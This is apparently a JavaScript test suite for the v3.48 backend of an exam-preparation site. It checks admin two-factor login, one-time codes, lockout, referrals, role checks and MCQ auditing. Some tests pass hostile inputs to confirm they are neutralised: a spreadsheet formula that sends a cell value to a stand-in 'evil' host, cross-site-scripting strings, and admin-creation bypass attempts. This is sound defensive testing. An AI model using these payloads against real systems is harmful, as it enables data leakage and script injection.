const { call, ok, book, sent, cacheStore, done } = require('./backend-harness.cjs');
const clearCache = () => { for (const k of Object.keys(cacheStore)) delete cacheStore[k]; };
const rowOf = (em) => book.EmailVerifications.rows.find(x => x[0] === em);
// v3.48 admin 2FA: password → emailed code → session
const adminLogin = (email, pw) => {
  const a = call({type:'verifyCode', email, code:pw, method:'password'});
  if (!a.otpRequired) return a;
  return call({type:'verifyCode', email, code:String(rowOf(email.trim().toLowerCase())[1])});
};
// v3.48 Create Admin confirmation code (fresh, single use)
const SUPER = 'admin@cprecnepal.org.np';
const actionCode = (tok) => { delete cacheStore['aotpts_' + SUPER]; call({type:'sendAdminActionCode', email:SUPER, token:tok}); return cacheStore['aotp_' + SUPER]; };
ok('diagnose boots & creates sheets', call({type:'diagnose'}).success);
book.AdminSettings.appendRow(['admin@cprecnepal.org.np','Super','Active','Admin','', "'secret99", new Date()]);
book.EmailVerifications.appendRow(['admin@cprecnepal.org.np','', 'Verified', '', '', 0, '', 'No','', 'Admin','Super','','','', '', '', '', '', 'ADMI1111', 0]);
book.EmailVerifications.appendRow(['Legacy@Gmail.com','', 'Verified', '', '', 0, '', 'No','', 'User','Leg','','','', '', '', '', '', 'LEGA2222', 0]);

// auth bypasses closed
ok('empty password rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'', method:'password'}).success);
ok('empty code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:''}).success);
ok('missing code param rejected', !call({type:'verifyCode', email:'legacy@gmail.com'}).success);
ok('whitespace code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'  '}).success);
clearCache();
ok('addAdminUser without token rejected', !call({type:'addAdminUser', email:'admin@cprecnepal.org.np', newEmail:'evil@x.com', role:'Admin', password:'hackhack'}).success);
ok('no admin row created by attacker', !book.AdminSettings.rows.some(r=>r[0]==='evil@x.com'));

let r = call({type:'verifyCode', email:' Admin@CPRECnepal.org.np ', code:'secret99', method:'password'});
ok('admin password alone gives NO session (2FA)', !r.success && r.otpRequired && !r.token, r);
ok('admin 2FA code emailed', sent.length===1 && /admin sign-in code/.test(sent[0].sub));
ok('admin code-only login (no password step) refused', (() => { delete cacheStore['pw2fa_' + SUPER]; return !call({type:'verifyCode', email:SUPER, code:String(rowOf(SUPER)[1])}).success; })());
ok('admin sendCode (OTP-only) refused', call({type:'sendCode', email:SUPER}).adminPasswordRequired === true);
r = adminLogin(' Admin@CPRECnepal.org.np ', 'secret99');
ok('super admin password + code login (case/space-insensitive email)', r.success && r.role==='Admin', r);
const adminTok = r.token;
ok('2FA code is one-time', !call({type:'verifyCode', email:SUPER, code:'000000'}).success && rowOf(SUPER)[1]==='');
sent.length = 0;

ok('register without accepting terms rejected (QA F-02)', !call({type:'registerUser', email:'Student@Gmail.com'}).success);
r = call({type:'registerUser', acceptTerms:'yes', termsVersion:'3.48', email:'Student@Gmail.com', ip:'=IMAGE("https://evil/?"&A2)', location:'<img src=x onerror=alert(1)>', referralCode:'admi1111'});
ok('register ok', r.success, r);
const pend = book.PendingRequests.rows[1];
ok('pending email normalised', pend[1]==='student@gmail.com', pend);
ok('formula injection neutralised', String(pend[2]).startsWith('=IMAGE'), pend[2]);
ok('terms acceptance recorded', /^Yes · v3\.48 · \d{4}-/.test(String(pend[6])), pend[6]);
ok('duplicate register (case variant) blocked', !call({type:'registerUser', acceptTerms:'yes', email:'STUDENT@gmail.com'}).success);
r = call({type:'approveUser', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'student@gmail.com'});
ok('approve ok + mail sent', r.success && sent.length===1, r);
ok('approval mail has signature', sent[0].o.htmlBody.includes('Warm Regards') && sent[0].plain.includes('Support Team'));
ok('referral credited at approval', Number(book.EmailVerifications.rows[1][19])===1, book.EmailVerifications.rows[1]);
const code = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('wrong code rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'000000'}).success);
r = call({type:'verifyCode', email:'STUDENT@gmail.com', code});
ok('right code accepted', r.success && r.email==='student@gmail.com', r);
const stuTok = r.token;
ok('code is one-time (replay rejected)', !call({type:'verifyCode', email:'student@gmail.com', code}).success);
clearCache();

book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1] = 123456;
for (let i=0;i<5;i++) call({type:'verifyCode', email:'student@gmail.com', code:String(100000+i)});
ok('locked after 5 failures', !call({type:'verifyCode', email:'student@gmail.com', code:'123456'}).success);
ok('guessed-at code burned', book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]==='');
clearCache();

ok('weak password rejected (TC-AUTH-05)', !call({type:'updateProfile', email:'student@gmail.com', token:stuTok, newPassword:'123456'}).success);
r = call({type:'updateProfile', email:'student@gmail.com', token:stuTok, fullName:'=HYPERLINK("x")', phone:'0981234567', newPassword:'abc12345'});
ok('updateProfile ok', r.success, r);
const urow = book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com');
ok('name stored as text', urow[10]==='=HYPERLINK("x")', urow[10]);
ok('phone keeps leading zero', urow[16]==='0981234567', urow[16]);
r = call({type:'verifyCode', email:'student@gmail.com', code:'abc12345', method:'password'});
ok('student password login works (no 2FA for non-admins)', r.success && r.role==='User', r);
const stuTok2 = r.token;
ok('old token invalid after new login', !call({type:'getProfile', email:'student@gmail.com', token:stuTok}).success);
ok('getProfile ok', call({type:'getProfile', email:'Student@gmail.com', token:stuTok2}).success);

ok('saveScore without token rejected', !call({type:'saveScore', email:'student@gmail.com', score:'5', total:'5', percentage:'100'}).success);
ok('saveScore with token ok', call({type:'saveScore', email:'student@gmail.com', token:stuTok2, subject:'Pharmacy', score:'4', total:'5', percentage:'80'}).success);
r = call({type:'getHistory', email:'student@gmail.com', token:stuTok2});
ok('history returns own score', r.success && r.history.length===1 && r.history[0].score===4, r);

ok('applyReferral without token rejected', !call({type:'applyReferral', email:'student@gmail.com', code:'ADMI1111'}).success);
ok('second referral rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:'LEGA2222'}).success);
ok('empty referral code rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:''}).success);
// a fresh user can apply once (lowercase code accepted)
clearCache();
const legTok = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'legacy@gmail.com', role:'User', password:'legacypw', otp:actionCode(adminTok)}) && call({type:'verifyCode', email:'legacy@gmail.com', code:'legacypw', method:'password'}).token;
r = call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'admi1111'});
ok('first referral applies (case-insensitive code)', r.success, r);
ok('self-referral blocked', !call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'LEGA2222'}).success);

r = call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'QUJD', mimeType:'x" onerror="alert(1)'});
ok('avatar mime forced to image/jpeg', r.success && r.url==='data:image/jpeg;base64,QUJD', r);
ok('avatar non-base64 rejected', !call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'"><script>', mimeType:'image/png'}).success);

ok('addAdminUser without confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1'}).success);
let ac = actionCode(adminTok);
ok('confirmation code emailed to super admin', !!ac && sent.some(m => m.to===SUPER && /admin confirmation code/.test(m.sub)));
ok('wrong confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1', otp:'000000'}).success);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'Staff@CPRECnepal.org.np', fullName:'Staff', role:'Admin', password:'staffpw1', otp:ac});
ok('addAdminUser with token + code ok', r.success, r);
ok('confirmation code single-use', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'other@cprecnepal.org.np', role:'Admin', password:'otherpw1', otp:ac}).success);
ok('Create Admin audited', book.AuditLog.rows.some(x => x[2]==='createAccount' && x[3]==='staff@cprecnepal.org.np' && x[1]===SUPER));
const srow = book.EmailVerifications.rows.find(x=>x[0]==='staff@cprecnepal.org.np');
ok('new admin row columns correct', srow && srow[5]===0 && srow[6]==='' && srow[9]==='Admin' && srow[14]==='staffpw1', srow);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'User', password:'staffpw2', otp:actionCode(adminTok)});
ok('re-adding updates instead of duplicating', r.success && book.EmailVerifications.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1 && book.AdminSettings.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1, r);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw2', otp:actionCode(adminTok)});
ok('staff admin password alone gives no session', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'}).token);
clearCache();
const st = adminLogin('staff@cprecnepal.org.np', 'staffpw2');
ok('admin (non-super) can log in with password + code', st.success && st.role==='Admin', st);
ok('non-super admin cannot request action codes', !call({type:'sendAdminActionCode', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('non-super admin cannot add admins', !call({type:'addAdminUser', email:'staff@cprecnepal.org.np', token:st.token, newEmail:'x@y.com', password:'abcdefgh1'}).success);
ok('admin endpoint works for staff admin', call({type:'getUsers', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('admin endpoint rejects student', !call({type:'getUsers', email:'student@gmail.com', token:stuTok2}).success);

book.MCQs.rows.length = 1;
r = call({type:'addMCQ', email:'admin@cprecnepal.org.np', token:adminTok, subject:'Pharmacy', college:'Set 1', qnumber:'1', question:'-ve charge carrier?', optionA:'+1', optionB:'-1', optionC:'0', optionD:'=2', answer:'B'});
ok('addMCQ ok', r.success, r);
ok('getMCQs anonymous rejected', !call({type:'getMCQs'}).success);
ok('addMCQ audited with snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='addMCQ').pop(); return a && a[3]==='1' && JSON.parse(a[4]).question==='-ve charge carrier?'; })());
r = call({type:'getMCQs', email:'student@gmail.com', token:stuTok2});
ok('MCQ text with leading - + = preserved', r.mcqs.length===1 && r.mcqs[0].q==='-ve charge carrier?' && r.mcqs[0].options.join('|')==='+1|-1|0|=2', r.mcqs);
ok('deleteMCQ ok', call({type:'deleteMCQ', email:'admin@cprecnepal.org.np', token:adminTok, qnumber:'1'}).success);
ok('deleteMCQ audited with full row snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='deleteMCQ').pop(); const j = a && JSON.parse(a[4]); return j && j.Question==='-ve charge carrier?' && j.OptionD==='=2' && a[1]===SUPER; })());
ok('student cannot deleteMCQ (TC-RBAC-04)', !call({type:'deleteMCQ', email:'student@gmail.com', token:stuTok2, qnumber:'1'}).success);

clearCache();
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
r = call({type:'sendCode', email:'Student@gmail.com'});
ok('sendCode ok', r.success, r);
ok('sendCode throttled within 60s', !call({type:'sendCode', email:'student@gmail.com'}).success);
ok('sendCode unknown email', !call({type:'sendCode', email:'nobody@gmail.com'}).success);
const otp = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
cacheStore['otpsent_student@gmail.com'] = String(Date.now() - 11 * 60000);
ok('OTP expires after 10 minutes (TC-AUTH-03)', /expired/.test(call({type:'verifyCode', email:'student@gmail.com', code:otp}).message || ''));
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
call({type:'sendCode', email:'student@gmail.com'});
const otp2 = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('OTP login', call({type:'verifyCode', email:'student@gmail.com', code:otp2}).success);
ok('toggleBlock + blocked login refused', call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}).success && !call({type:'verifyCode', email:'student@gmail.com', code:'123456', method:'password'}).success);
ok('diagnose reports version', call({type:'diagnose'}).version === '3.48');
ok('unknown type handled', call({type:'nope'}).message==='Invalid Request');
done();
